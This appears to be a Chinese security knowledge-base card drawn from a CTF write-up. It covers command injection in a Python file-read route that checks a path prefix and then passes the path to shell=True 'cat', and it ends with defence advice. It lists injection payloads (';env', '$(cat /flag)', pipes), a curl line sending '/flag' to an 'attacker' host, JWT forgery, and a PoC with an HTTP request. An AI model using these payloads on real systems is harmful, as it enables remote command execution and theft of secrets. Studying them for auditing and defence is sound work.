---
id: web-generic-command-injection-file-path-prefix-check-shell-cat-semicolon
title: 文件读取接口对拼接路径做 normpath+startswith 前缀校验，却把路径拼进 shell=True 的 cat：file 参数用分号或 $() 在路径内注入命令
type: scenario
domain: web
path: web/generic
technique: python-path-prefix-check-shell-concat-command-injection
tags:
- command-injection
- python
- flask
- subprocess
- path-validation
- shell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1142
  verified_at: '2026-12-13T09:58:55+08:00'
  notes: 已对照原文源码与 Burp 截图核对；修正 cat 分号执行时 stderr 与退出码描述
url: /docs/web/generic/web-generic-command-injection-file-path-prefix-check-shell-cat-semicolon/
draft: false
kb_aliases:
- 路径前缀校验后的命令注入
- normpath startswith 校验绕过
- subprocess shell=True 路径拼接
- file 参数分号注入
- cat 拼接命令注入
---

## 一句话结论

当文件读取接口先做 `os.path.join(BASE, user_input)` + `os.path.normpath()` + `startswith(BASE)` 的“路径前缀校验”，随后又把校验后的路径用 f-string 拼进 `subprocess.check_output(f'cat {path}', shell=True)` 时，前缀校验只保证字符串以目标目录开头，并不会清除其中的 shell 元字符；`file=Web;env` 得到 `<BASE>/Web;env` 通过校验，却被 `/bin/sh -c` 解释为 `cat <BASE>/Web ; env`，从而执行任意命令。

## 原理

- **校验与使用方式不匹配**：`normpath` 只规范化 `.`/`..`/斜杠，不会删除 `;`、`|`、`&`、`$()`、反引号、空格、换行等 shell 元字符；`join` 之后路径字符串仍然以 `BASE` 开头，`startswith` 判断为真。
- **`shell=True` 把整串交给 shell 解释**：`subprocess.check_output(f'cat {file_path}', shell=True)` 等价于 `/bin/sh -c "cat <file_path>"`。`file_path` 形如 `/var/www/html/src/docs/Web;env`，shell 先执行 `cat /var/www/html/src/docs/Web`（文件不存在，报错只进 stderr、不进入被捕获的 stdout），分号后的 `env` 随后执行且整条命令以其退出码 0 结束，`check_output` 返回的 stdout 即环境变量列表，通常包含 FLAG。
- **绕过前缀校验的常见载荷形态**：
  - 分号/换行：`Web;env`、`x\nid`；
  - 命令替换：`$(cat /flag)`、`` `id` ``，即使不截断整条命令也会先求值；
  - 管道/与或：`x|id`、`x&&id`、`x||id`；
  - 空格注入额外参数：`x --help`、`x -r /etc/passwd`（当校验只做前缀时，路径里的空格同样不被拦）。
- **为什么审计容易漏**：代码里出现了 `normpath` 和 `startswith`，表面上已经防了目录穿越；但漏洞点不是穿越而是“校验后仍进入 shell 解释器”，两者是不同信任边界。只要拼接后交给 shell，校验就必须同时限制 shell 元字符，或干脆不经过 shell。
- **前置条件通常还有一层**：本题该路由要求 admin 角色（JWT），源码泄露的硬编码 `JWT_SECRET_KEY` 使其可伪造；注入点本身与认证无关，属于“登录后命令执行”，但真实系统里也可能出现在无需认证的下载/预览接口。

## 触发条件

- Python Web 应用把用户可控的路径/文件名先做字符串级前缀校验，再拼进 `subprocess.*(..., shell=True)`、`os.system`、`os.popen` 等 shell 接口。
- 校验只比较字符串前缀（`startswith`/`in`/正则），未使用 `realpath` 归一化后比较，也未禁止元字符。
- 目标目录存在且进程对 shell、命令（`cat` 等）可执行；Web 进程环境变量里有敏感值或文件系统可读。
- 回显可选：无回显时可用 `;curl`、`;wget` 带外，或把结果写入 Web 目录。

## 利用步骤

1. 审计代码：定位“路径参数 → join/normpath/startswith → subprocess(shell=True)”的数据流，确认校验发生在拼接之后、shell 解释之前。
2. 构造“前缀合法 + 元字符”的输入：`file=Web;env`；URL 编码提交为 `file=Web%3Benv`，避免客户端/网关处理分号。
3. 若被 WAF 拦分号，改用命令替换 `file=$(env)`（路径变为 `<BASE>/$(env)`，`cat` 执行前命令替换先求值）、换行 `%0A`，或 `|`/`&&`。
4. 观察回显的命令输出（本题接口返回的是 `env` 的 stdout；`cat` 的报错只进服务端 stderr）；无回显时改为 `;curl http://attacker/?d=$(cat /flag)` 或写文件到静态目录。
5. 需要前置认证时，先利用源码泄露/弱密钥伪造会话或 JWT，再带凭证请求注入路由。

## PoC

```python
import os, subprocess
DOCUMENT_DIR = "/var/www/html/src/docs"
file = "Web;env"                                   # 攻击者控制
file_path = os.path.normpath(os.path.join(DOCUMENT_DIR, file))
assert file_path.startswith(DOCUMENT_DIR)          # True，校验通过
subprocess.check_output(f"cat {file_path}", shell=True, text=True)
# shell 实际执行: cat /var/www/html/src/docs/Web;env
# → 分号后 env 执行成功，其 stdout 被 check_output 返回（含 FLAG）；cat 的报错只进 stderr
```

```http
GET /page?file=Web%3Benv HTTP/1.1
Host: target
Cookie: jwt=<admin token>
```

说明：PoC 依据原文路由代码整理，未对真实目标执行；原文以 Burp 截图展示了 `Web;env` 的回显中包含环境变量形式的 flag。

## 变体与关联

- 同类“部分可控文件名 + 下游命令拼接”见 [[web-generic-command-injection-upload-filename-os-system]]、[[web-generic-command-injection-upload-filename-chmod-os-system]]：入口是上传文件名，本卡入口是文件读取参数且多了一层路径前缀校验。
- 若校验改用 `os.path.realpath` 并比较公共前缀，字符串层面的 `;` 仍能通过（realpath 不处理元字符），只有禁止 shell 才能真正修复；若同时禁止元字符但允许空格，仍可用参数注入（如 `--help`）。
- 无回显时的带外技巧可参考命令注入通用卡与 [[web-generic-command-injection-wget-argument-injection-newline-body-file-exfil]]。
- 前置认证伪造见 [[web-generic-jwt-example-config-hardcoded-secret]]（源码泄露的硬编码 HS256 密钥伪造 admin）。

## 检测与防御

- 不要用 `shell=True`；改用列表参数 `subprocess.check_output(["cat", file_path])`，路径中的元字符只会被当作文件名。
- 路径校验用 `realpath`/`resolve()` 归一化后再判断 `commonpath`，并限制字符集为文件名白名单（如 `^[A-Za-z0-9._-]+$`）。
- 读取文件优先用语言内建 API（`open()`/`send_file`），彻底绕开外部命令。
- 监控请求参数中出现 `;`、`|`、`$(`、反引号、换行等 shell 元字符并拼接到文件类参数的流量。
